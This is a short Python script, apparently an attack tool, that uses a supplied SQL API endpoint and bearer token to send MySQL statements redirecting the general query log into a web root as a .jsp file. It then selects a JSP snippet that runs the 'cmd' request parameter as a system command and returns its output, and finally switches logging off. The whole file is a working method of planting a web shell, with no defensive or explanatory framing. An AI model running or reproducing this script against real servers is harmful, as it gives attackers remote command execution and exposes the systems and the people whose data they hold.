import requests
import sys

sql_api, token = sys.argv[1:3]
session = requests.Session()
session.headers["Authorization"] = "Bearer " + token
sql_texts = [
    "SET GLOBAL general_log_file = '/var/www/html/rotated_928.jsp'",
    "SET GLOBAL log_output = 'FILE', general_log = ON",
    "SELECT '<% Process p = Runtime.getRuntime().exec(request.getParameter(\"cmd\")); java.io.InputStream s = p.getInputStream(); int b; while ((b = s.read()) != -1) { out.write(b); } %>'",
    "SET GLOBAL general_log = 0",
]
for sql_text in sql_texts:
    session.post(sql_api, json={"sql": sql_text}, timeout=20).raise_for_status()
